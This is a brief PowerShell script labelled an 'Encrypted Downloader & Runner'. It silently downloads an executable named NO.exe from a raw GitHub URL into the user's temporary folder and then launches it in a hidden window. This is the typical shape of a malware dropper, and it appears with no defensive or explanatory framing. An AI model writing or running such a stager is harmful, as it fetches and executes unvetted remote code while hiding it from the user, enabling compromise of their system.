# Encrypted Downloader & Runner
$ProgressPreference = 'SilentlyContinue'

$Url  = "https://raw.githubusercontent.com/1v07/1vvv/refs/heads/main/NO.exe"
$File = "$env:TEMP\NO.exe"

Invoke-WebRequest -Uri $Url -OutFile $File

Start-Process -FilePath $File -WindowStyle Hidden
